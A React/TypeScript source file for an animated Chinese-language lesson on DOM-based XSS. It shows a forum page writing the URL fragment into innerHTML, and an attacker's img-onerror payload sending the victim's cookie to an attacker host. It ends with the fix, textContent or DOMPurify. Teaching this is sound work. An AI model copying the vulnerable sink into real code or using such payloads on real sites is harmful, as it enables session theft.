import type { ReactNode } from 'react'
import { IconDoc } from '../../../components/icons'
import { Recap } from '../../../lesson/Recap'
import type { SimLessonData } from '../../../lesson/SimLesson'
import { DevTools, DtElements, DtSources, Mk, Note } from '../../../real/Browser'
import type { UrlPart } from '../../../real/Browser'
import { CodeLines, Raw, Sec, Win } from '../../../real/panels'
import type { CodeRow } from '../../../real/panels'
import { Forum, ForumHello, ForumHome } from '../../../real/sites'
import { Column, Stack } from '../../../scene/Scene'
import { AttackerBrowser, CAST, CHIP_LEAKED, CHIP_OK, CHIP_READ, COOKIE, COOKIE_VALUE, EvilTerminal, FORUM, IMG, STEAL, ServerPanel, VictimBrowser, XIAOMEI, clip } from '../kit'

/* ═══════════════════════════════════════════════════════════════
   DOM 型 XSS
   惡意內容放在網址的 # 後面，從頭到尾沒有送到伺服器；
   是頁面裡的 JavaScript 自己把它寫進 DOM。
   ═══════════════════════════════════════════════════════════════ */

const HELLO: UrlPart = ['/hello#', 'path']
const GOOD_URL: UrlPart[] = [FORUM, HELLO, ['小美', 'warn']]
const EVIL_URL: UrlPart[] = [FORUM, HELLO, [IMG, 'danger']]
const IMG_DOM = `<img src="x" onerror="${STEAL}">`

const SERVER_CODE = (active: boolean): CodeRow[] => [
  { text: `app.get('/hello', (req, res) => {` },
  { text: `  res.sendFile('hello.html')`, tone: active ? 'active' : undefined, val: active ? '每個人拿到的都一樣' : undefined },
  { text: `})` },
]
const STATIC_HTML = '<h2 id="hi"></h2>\n<script src="hello.js"></script>'

/** 頁面裡的前端程式（顯示在 DevTools 的 Sources） */
function helloJs(step: 0 | 1 | 2, name?: string, bad = false): CodeRow[] {
  return [
    {
      text: `const name = decodeURIComponent(location.hash.slice(1))`,
      tone: step === 1 ? 'active' : undefined,
      val: step >= 1 && name ? `name = "${clip(name, 24)}"` : undefined,
      valTone: bad ? 'danger' : undefined,
    },
    {
      text: `document.querySelector('#hi').innerHTML = '嗨，' + name + '！'`,
      tone: step === 2 ? 'active' : undefined,
      marks: step === 2 ? [{ text: 'innerHTML', tone: bad ? 'danger' : 'warn' }] : undefined,
    },
  ]
}

const brokenImg = <i className="f-broken" title="載入失敗的圖片" />

function DomAnatomy({ n }: { n: number }) {
  const rows = [
    { code: 'forum.example/hello', say: '真的論壇網址', cls: 'ok' },
    { code: '#', say: '「#」之後的內容，瀏覽器不會送給伺服器', cls: 'good' },
    { code: '<img src=x', say: '一張一定會載入失敗的圖片', cls: 'bad' },
    { code: ' onerror="…"', say: '載入失敗時要執行的程式', cls: 'bad' },
    { code: `  ${STEAL}`, say: '把 cookie 送到攻擊者的主機', cls: 'hot' },
  ]
  return (
    <div className="anat">
      <h4>這條網址裡有什麼？</h4>
      {rows.slice(0, n).map((r) => (
        <div key={r.code} className={`anat-row ${r.cls}`}>
          <code>{r.code}</code>
          <span>{r.say}</span>
        </div>
      ))}
    </div>
  )
}

/** 小美的瀏覽器：歡迎頁已經被注入之後的樣子 */
function injectedPage(opts: { cookie?: typeof CHIP_OK; devtools?: ReactNode } = {}) {
  return (
    <VictimBrowser tab="歡迎 - 喵喵論壇" url={EVIL_URL} cookie={opts.cookie} devtools={opts.devtools}>
      <Forum user={XIAOMEI}>
        <ForumHello
          greeting={
            <>
              嗨，<Mk tone="danger">{brokenImg}</Mk>！
            </>
          }
        />
      </Forum>
    </VictimBrowser>
  )
}

const INJECTED_DOM = (
  <DevTools tab="Elements" height={124}>
    <DtElements
      lines={[
        { d: 0, html: '<h2 id="hi">' },
        { d: 1, html: `嗨，${IMG_DOM}！`, tone: 'danger', marks: [{ text: IMG_DOM, tone: 'danger' }] },
        { d: 0, html: '</h2>' },
      ]}
    />
  </DevTools>
)

export const xssDom: SimLessonData = {
  id: 'xss-dom',
  title: 'DOM 型 XSS',
  cast: CAST,
  next: { label: '下一課：四層防禦', to: '/learn/xss-defense' },
  beats: [
    /* ───────── 1. 正常情況 ───────── */
    {
      id: 'normal',
      label: '前端填名字',
      title: '這一頁的名字，是瀏覽器自己填上去的',
      text: (
        <>
          網址 <code>#</code> 後面的「小美」<strong>不會送到伺服器</strong>——伺服器回給每個人的都是同一份 HTML。是頁面裡的 <code>hello.js</code> 從網址讀出名字，再用 <code>innerHTML</code> 寫進標題。
        </>
      ),
      duration: 8.6,
      scene: (t) => {
        const go = t.at(0.5)
        const arrived = t.at(1.7)
        const coded = t.at(2.2)
        const back = t.at(3.7)
        const dev = t.at(4.1)
        const step = t.at(5.4) ? 2 : t.at(4.6) ? 1 : 0
        const filled = t.at(5.9)
        return {
          left: (
            <Stack
              items={[
                {
                  id: 'victim',
                  node: (
                    <VictimBrowser
                      tab={back ? '歡迎 - 喵喵論壇' : go ? '載入中…' : '喵喵論壇'}
                      url={go ? GOOD_URL : [FORUM, ['/', 'path']]}
                      loading={go && !back}
                      note={
                        t.at(6.5) && (
                          <Note arrow="left" style={{ left: 168, top: 78 }}>
                            名字是瀏覽器裡的 JavaScript 填的
                          </Note>
                        )
                      }
                      devtools={
                        dev && (
                          <DevTools tab="Sources" height={124}>
                            <DtSources file="forum.example/hello.js">
                              <CodeLines rows={helloJs(step as 0 | 1 | 2, '小美')} />
                            </DtSources>
                          </DevTools>
                        )
                      }
                    >
                      {go ? (
                        back && (
                          <Forum user={XIAOMEI}>
                            <ForumHello
                              ready={filled}
                              greeting={
                                <>
                                  嗨，<Mk>小美</Mk>！
                                </>
                              }
                            />
                          </Forum>
                        )
                      ) : (
                        <Forum user={XIAOMEI}>
                          <ForumHome />
                        </Forum>
                      )}
                    </VictimBrowser>
                  ),
                },
              ]}
            />
          ),
          right: (
            <Column
              items={[
                {
                  id: 'server',
                  node: (
                    <ServerPanel
                      request={arrived ? { text: 'GET /hello\n# 網址裡「#小美」這一段，瀏覽器沒有送出來' } : null}
                      code={SERVER_CODE(coded && !back)}
                      response={coded ? { text: STATIC_HTML } : null}
                    />
                  ),
                },
              ]}
            />
          ),
          nodes: { server: { busy: arrived && !t.at(2.8) } },
          links: [
            { from: 'victim', to: 'server' },
            { from: 'server', to: 'code', kind: 'zoom' },
          ],
          flows: [
            { id: 'req', from: 'victim', to: 'server', token: 'request', label: 'GET /hello', start: 0.7, end: 1.7 },
            { id: 'res', from: 'server', to: 'victim', token: 'response', label: '200 OK · hello.html', start: 2.7, end: 3.7 },
          ],
          cursor: null,
        }
      },
    },

    /* ───────── 2. 攻擊者改 # 後面 ───────── */
    {
      id: 'craft',
      label: '改掉 # 後面',
      title: '攻擊者把 # 後面換成一個會出錯的 <img>',
      text: (
        <>
          用 <code>innerHTML</code> 插入的 <code>&lt;script&gt;</code> 不會執行，所以他改用 <code>&lt;img&gt;</code>：圖片的網址是壞的，一定載入失敗，瀏覽器就會執行 <code>onerror</code> 裡的程式。
        </>
      ),
      duration: 7.4,
      scene: (t) => {
        const typed = t.typed(IMG, 1.1, 44)
        const typing = t.at(0.8) && !t.at(3.0)
        const n = t.at(4.9) ? 5 : t.at(4.5) ? 4 : t.at(4.1) ? 3 : t.at(3.7) ? 2 : t.at(3.3) ? 1 : 0
        return {
          left: (
            <Stack
              items={[
                {
                  id: 'attacker',
                  node: (
                    <AttackerBrowser
                      tab="歡迎 - 喵喵論壇"
                      url={t.at(0.8) ? [FORUM, HELLO, [typed, 'danger']] : GOOD_URL}
                      urlFocus={typing}
                      urlTail={typing}
                      note={n > 0 && <DomAnatomy n={n} />}
                    >
                      <Forum user={null}>
                        <ForumHello greeting="嗨，小美！" />
                      </Forum>
                    </AttackerBrowser>
                  ),
                },
                {
                  id: 'victim',
                  node: (
                    <VictimBrowser tab="歡迎 - 喵喵論壇" url={GOOD_URL}>
                      <Forum user={XIAOMEI}>
                        <ForumHello greeting="嗨，小美！" />
                      </Forum>
                    </VictimBrowser>
                  ),
                },
              ]}
            />
          ),
          right: <Column items={[{ id: 'term', node: <EvilTerminal /> }]} />,
          nodes: { server: {}, evil: {} },
          links: [{ from: 'evil', to: 'term', kind: 'zoom' }],
          cursor: t.at(3.2) ? { to: 'attacker:url', hide: true } : t.at(0.3) ? { to: 'attacker:url', dx: 0.55, press: t.at(0.8) } : { to: 'attacker:view' },
        }
      },
    },

    /* ───────── 3. 小美打開，伺服器什麼都沒看到 ───────── */
    {
      id: 'open',
      label: '伺服器沒看到',
      title: '小美打開連結——伺服器收到的請求完全正常',
      text: (
        <>
          攻擊者一樣用信件或訊息把連結傳給小美。她一打開，瀏覽器只送出 <code>GET /hello</code>：惡意內容在 <code>#</code> 後面，<strong>還留在網址列裡，根本沒有離開過瀏覽器</strong>。
        </>
      ),
      duration: 7.4,
      scene: (t) => {
        const go = t.at(0.5)
        const arrived = t.at(1.7)
        const coded = t.at(2.2)
        const back = t.at(3.7)
        return {
          left: (
            <Stack
              items={[
                {
                  id: 'victim',
                  node: (
                    <VictimBrowser
                      tab={back ? '歡迎 - 喵喵論壇' : go ? '載入中…' : '歡迎 - 喵喵論壇'}
                      url={go ? EVIL_URL : GOOD_URL}
                      loading={go && !back}
                      note={
                        t.at(4.4) && (
                          <Note tone="danger" arrow="up" style={{ left: 190, top: 6 }}>
                            惡意內容只存在網址列，沒有被送出去
                          </Note>
                        )
                      }
                    >
                      {go ? (
                        back && (
                          <Forum user={XIAOMEI}>
                            <ForumHello ready={false} greeting="" />
                          </Forum>
                        )
                      ) : (
                        <Forum user={XIAOMEI}>
                          <ForumHello greeting="嗨，小美！" />
                        </Forum>
                      )}
                    </VictimBrowser>
                  ),
                },
              ]}
            />
          ),
          right: (
            <Column
              items={[
                {
                  id: 'server',
                  grow: 2.6,
                  node: (
                    <ServerPanel
                      request={arrived ? { text: 'GET /hello\n# 和上一次一模一樣，看不出任何異狀', marks: [{ text: 'GET /hello', tone: 'safe' }] } : null}
                      code={SERVER_CODE(coded && !back)}
                      response={coded ? { text: STATIC_HTML } : null}
                    />
                  ),
                },
                { id: 'term', grow: 1, node: <EvilTerminal /> },
              ]}
            />
          ),
          nodes: {
            server: { busy: arrived && !t.at(2.8), tone: coded ? 'safe' : 'idle' },
            evil: {},
          },
          links: [
            { from: 'victim', to: 'server' },
            { from: 'server', to: 'code', kind: 'zoom' },
            { from: 'evil', to: 'term', kind: 'zoom' },
          ],
          flows: [
            { id: 'req', from: 'victim', to: 'server', token: 'request', label: 'GET /hello', start: 0.7, end: 1.7 },
            { id: 'res', from: 'server', to: 'victim', token: 'response', label: '200 OK · hello.html（乾淨的）', start: 2.7, end: 3.7 },
          ],
          cursor: null,
        }
      },
    },

    /* ───────── 4. 前端程式把它寫進頁面 ───────── */
    {
      id: 'inject',
      label: '寫進頁面',
      title: '頁面裡的 JavaScript，親手把它寫進了 DOM',
      text: (
        <>
          <code>hello.js</code> 照常讀出 <code>#</code> 後面的字，用 <code>innerHTML</code> 寫進標題——瀏覽器於是建立了一個 <code>&lt;img&gt;</code>。圖片載入失敗，<code>onerror</code> 觸發，<strong>cookie 就被送走了</strong>。
        </>
      ),
      duration: 8.4,
      scene: (t) => {
        const step = t.at(1.5) ? 2 : t.at(0.6) ? 1 : 0
        const written = t.at(2.2)
        const elements = t.at(3.0)
        const read = t.at(3.4)
        const got = t.at(5.0)
        return {
          left: (
            <Stack
              items={[
                {
                  id: 'victim',
                  node: (
                    <VictimBrowser
                      tab="歡迎 - 喵喵論壇"
                      url={EVIL_URL}
                      cookie={got ? CHIP_LEAKED : read ? CHIP_READ : CHIP_OK}
                      note={
                        written &&
                        t.at(2.5) && (
                          <Note tone="danger" arrow="left" style={{ left: 142, top: 78 }}>
                            多了一張載入失敗的圖片 → 觸發 onerror
                          </Note>
                        )
                      }
                      devtools={
                        elements ? (
                          INJECTED_DOM
                        ) : (
                          <DevTools tab="Sources" height={124}>
                            <DtSources file="forum.example/hello.js">
                              <CodeLines rows={helloJs(step as 0 | 1 | 2, IMG, true)} />
                            </DtSources>
                          </DevTools>
                        )
                      }
                    >
                      <Forum user={XIAOMEI}>
                        <ForumHello
                          ready={written}
                          greeting={
                            <>
                              嗨，<Mk tone="danger">{brokenImg}</Mk>！
                            </>
                          }
                        />
                      </Forum>
                    </VictimBrowser>
                  ),
                },
              ]}
            />
          ),
          right: (
            <Column
              items={[
                {
                  id: 'term',
                  node: (
                    <EvilTerminal
                      lines={
                        got
                          ? [
                              { text: `GET /c?${COOKIE}`, kind: 'hit' },
                              {
                                text: (
                                  <>
                                    ↳ 來自小美的瀏覽器　拿到 <mark>{COOKIE_VALUE}</mark>
                                  </>
                                ),
                                kind: 'ok',
                              },
                            ]
                          : []
                      }
                    />
                  ),
                },
              ]}
            />
          ),
          nodes: { server: {}, evil: { tone: got ? 'danger' : 'idle', busy: got, badge: got ? { text: '收到 cookie！', tone: 'yellow' } : null } },
          links: [
            { from: 'victim', to: 'evil' },
            { from: 'evil', to: 'term', kind: 'zoom' },
          ],
          flows: [{ id: 'leak', from: 'victim', to: 'evil', token: 'cookie', label: `GET /c?${clip(COOKIE, 18)}`, start: 3.7, end: 5.0 }],
          cursor: null,
        }
      },
    },

    /* ───────── 5. 伺服器的紀錄 ───────── */
    {
      id: 'nolog',
      label: '查不到痕跡',
      title: '回頭看伺服器的紀錄：什麼痕跡都沒有',
      text: (
        <>
          論壇伺服器只看到兩筆再正常不過的請求。惡意內容<strong>從頭到尾沒有經過伺服器</strong>，所以伺服器端的檢查、防火牆都攔不到——要修的是前端那一行 <code>innerHTML</code>。
        </>
      ),
      duration: 4.2,
      scene: (t) => ({
        left: <Stack items={[{ id: 'victim', node: injectedPage({ cookie: CHIP_LEAKED, devtools: INJECTED_DOM }) }]} />,
        right: (
          <Column
            items={[
              {
                id: 'log',
                grow: 1.25,
                node: (
                  <Win title="access.log" icon={<IconDoc size={14} />} chip="forum.example 伺服器" port="code" portAt={0.3}>
                    <Sec label="伺服器收到的所有請求">
                      <Raw text={'10:02:11  GET /hello      200\n10:02:11  GET /hello.js   200'} lang="text" />
                    </Sec>
                    <Sec label="有沒有看到 <img onerror=…> ？" show={t.at(1.2)} wait="…" grow>
                      <Raw text={'完全沒有。\n# 它一直留在「#」後面，沒有離開過瀏覽器'} />
                    </Sec>
                  </Win>
                ),
              },
              {
                id: 'term',
                grow: 1,
                node: (
                  <EvilTerminal
                    portAt={0.6}
                    lines={[
                      { text: `GET /c?${COOKIE}`, kind: 'hit' },
                      {
                        text: (
                          <>
                            ↳ 拿到 <mark>{COOKIE_VALUE}</mark>
                          </>
                        ),
                        kind: 'ok',
                      },
                    ]}
                  />
                ),
              },
            ]}
          />
        ),
        nodes: { server: { tone: 'safe' }, evil: { tone: 'danger' } },
        links: [
          { from: 'server', to: 'code', kind: 'zoom' },
          { from: 'evil', to: 'term', kind: 'zoom' },
        ],
        cursor: null,
      }),
    },

    /* ───────── 6. 回顧 ───────── */
    {
      id: 'recap',
      label: '三種比較',
      title: '回顧：三種 XSS 差在哪裡',
      text: (
        <>
          三種 XSS 的結果一樣——攻擊者的程式在受害者的瀏覽器裡、以網站的身分執行。差別只在：<strong>惡意內容藏在哪裡、是誰把它放進頁面</strong>。
        </>
      ),
      duration: 2.2,
      scene: () => ({
        left: <Stack items={[{ id: 'victim', node: injectedPage({ cookie: CHIP_LEAKED }) }]} />,
        right: (
          <Column
            items={[
              {
                id: 'recap',
                node: (
                  <Recap
                    title="三種 XSS 的差別"
                    footLabel="DOM 型怎麼修"
                    foot={
                      <>
                        顯示文字用 <code>textContent</code>，不要用 <code>innerHTML</code>。真的需要插入 HTML 時，先用 DOMPurify 這類函式庫淨化。
                      </>
                    }
                  >
                    <table>
                      <thead>
                        <tr>
                          <th>類型</th>
                          <th>惡意內容藏在</th>
                          <th>誰把它放進頁面</th>
                        </tr>
                      </thead>
                      <tbody>
                        <tr>
                          <td>儲存型</td>
                          <td>網站的資料庫</td>
                          <td>伺服器</td>
                        </tr>
                        <tr>
                          <td>反射型</td>
                          <td>請求（網址參數）</td>
                          <td>伺服器</td>
                        </tr>
                        <tr className="me">
                          <td>DOM 型</td>
                          <td>網址的 # 後面</td>
                          <td>瀏覽器裡的 JS</td>
                        </tr>
                      </tbody>
                    </table>
                  </Recap>
                ),
              },
            ]}
          />
        ),
        nodes: { server: {}, evil: { tone: 'danger' } },
        cursor: null,
      }),
    },
  ],
}
